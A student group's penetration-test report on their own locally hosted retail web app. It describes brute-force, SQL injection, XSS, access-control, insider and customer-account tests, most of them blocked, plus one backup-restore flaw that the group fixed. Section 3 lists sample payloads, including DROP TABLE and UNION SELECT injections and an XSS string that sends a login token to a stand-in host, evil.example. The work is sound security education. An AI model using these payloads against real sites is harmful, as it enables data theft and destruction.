# Attacker Report: RetailShield AI

| | |
|---|---|
| Course | Enterprise Systems, BSIT F23 |
| Group | [Group No.], Aatka Mustafa (1079), Sumaira Bibi (1063), Aleeza Muqadas (1013), BSIT/FOC/F23/A |
| Target | RetailShield AI, our own copy running on our laptop |
| Date of test | 6 December 2026 |
| Tool | `attack/retailshield_attack.py`, written by our group in Python |

## 1. Rules we followed

- We only attacked our own system, on our own computer.
- All data was dummy data. No real customers, prices or passwords were used.
- The tool refuses to attack any address on the internet. It only allows this computer, or a private lab machine when started with `--lab`.
- We followed PECA 2016 and did not touch any system we were not allowed to test.

## 2. Test setup

| Item | Value |
|---|---|
| Operating system | Windows 11 |
| Backend | Django 6.1 with Django REST Framework, SQLite, `http://127.0.0.1:8000` |
| Frontend | React with Vite, `http://localhost:5173` |
| Attacker accounts | `lahore_staff` (staff), `islamabad_admin` (branch admin), `ali_raza` (customer), and no account at all |
| Victim of password guessing | `Karachi_staff` |

How to repeat the test:

```
cd RetailShield\attack
python retailshield_attack.py
python retailshield_attack.py --damage
```

## 3. The attacks

### Attack 1: Password guessing (brute force)

- Goal: find the password of `Karachi_staff` by trying common passwords.
- Method: 8 login attempts. The real password was number 7 in the list.
- Result: attempts 1 to 5 got "Wrong username/email or password". From attempt 6 the server answered "Too many failed attempts. Try again in 15 minutes." Even the correct password was refused.
- Verdict: blocked.

### Attack 2: SQL injection

- Goal: log in without a password, read other branches' products, or delete a table.
- Login box: `' OR '1'='1' --`, `admin' --`, `" OR ""="`
- Search box: `' OR 1=1 --`, `%' OR branch_id<>0 --`, `' UNION SELECT username, password ... FROM auth_user --`, `'; DROP TABLE inventory_product; --`
- Result: every login failed. Every search returned 0 rows with no server error. The products table was still there afterwards with all 24 products.
- Verdict: blocked.

### Attack 3: Cross-site scripting (XSS)

- Goal: save JavaScript in a product name or a profile name, so it runs in other users' browsers and steals their login token.
- Inputs: `<script>alert('hacked')</script>`, `<img src=x onerror=alert(document.cookie)>`, `<svg onload=fetch('http://evil.example/'+localStorage.token)>`
- Result: every input was refused with "The characters < and > are not allowed." Nothing was saved. The server also sends a Content-Security-Policy header that only allows our own scripts.
- Verdict: blocked.

### Attack 4: Broken access control

- Goal: as the staff user `lahore_staff`, read or change other branches' data and use admin functions.
- Tests:
  - Using the API with no login and with a fake token.
  - Guessing product IDs to read other branches' products.
  - Changing, deleting and selling another branch's product.
  - Buying a Rs 220 product for Rs 1 by sending a fake price.
  - Calling admin functions directly: create a super admin, create a branch, read audit logs, list, make and restore backups, add a supplier.
- Result: every request was refused (401, 403, 404 or 400). The fake price was ignored and the real Rs 220 was charged.
- Verdict: blocked.

### Attack 5: Insider attack with a stolen password

- Scenario: the attacker has stolen the password of `islamabad_admin`, who is allowed to edit Islamabad stock.
- Method: `--damage` sets the stock of all 24 Islamabad products to 0 and their price to Rs 1.
- Result: the change went through. This is expected, because a correct password gives real access. This attack tests whether the defender can find out what happened and recover. See the Defender Report.

### Attack 6: Online shop (customer account)

- Goal: as the customer `ali_raza`, open staff pages, read or cancel other customers' orders, and pay less than the real price.
- Tests: open 6 staff APIs, guess order IDs 1 to 80, cancel someone else's order, send a fake price and total, order -5 and 100000 items, check out to another customer's address.
- Result: all 12 tests were blocked. Staff pages gave 403, other orders gave 404, the real price was charged, and bad quantities and other addresses gave 400.
- Verdict: blocked.

## 4. Summary

| Attack | Tests | Blocked |
|---|---|---|
| 1. Password guessing | 8 | 8 |
| 2. SQL injection | 9 | 9 |
| 3. XSS | 5 | 5 |
| 4. Broken access control | 15 | 15 |
| 6. Online shop | 12 | 12 |
| Total | 49 | 49 |
| 5. Insider attack | 1 | not blocked, but detected and recovered |

The full results table is in `ATTACK_RESULTS.md`.

## 5. Weakness we found and fixed

During attack 5 we restored a backup after the attack. The restore also brought back the old user table, so the attacker's account became active again with its old password, and its old login token worked again.

We changed the restore so that it keeps every user's current password and active status, and logs everyone out. After the fix, the attacker's token is rejected and the attacker cannot log in.

## 6. Conclusion

All 49 automated attacks were blocked. The only successful action, the insider attack with a stolen password, was found in the audit log, the account was disabled, and the data was recovered from a verified backup without losing the evidence.
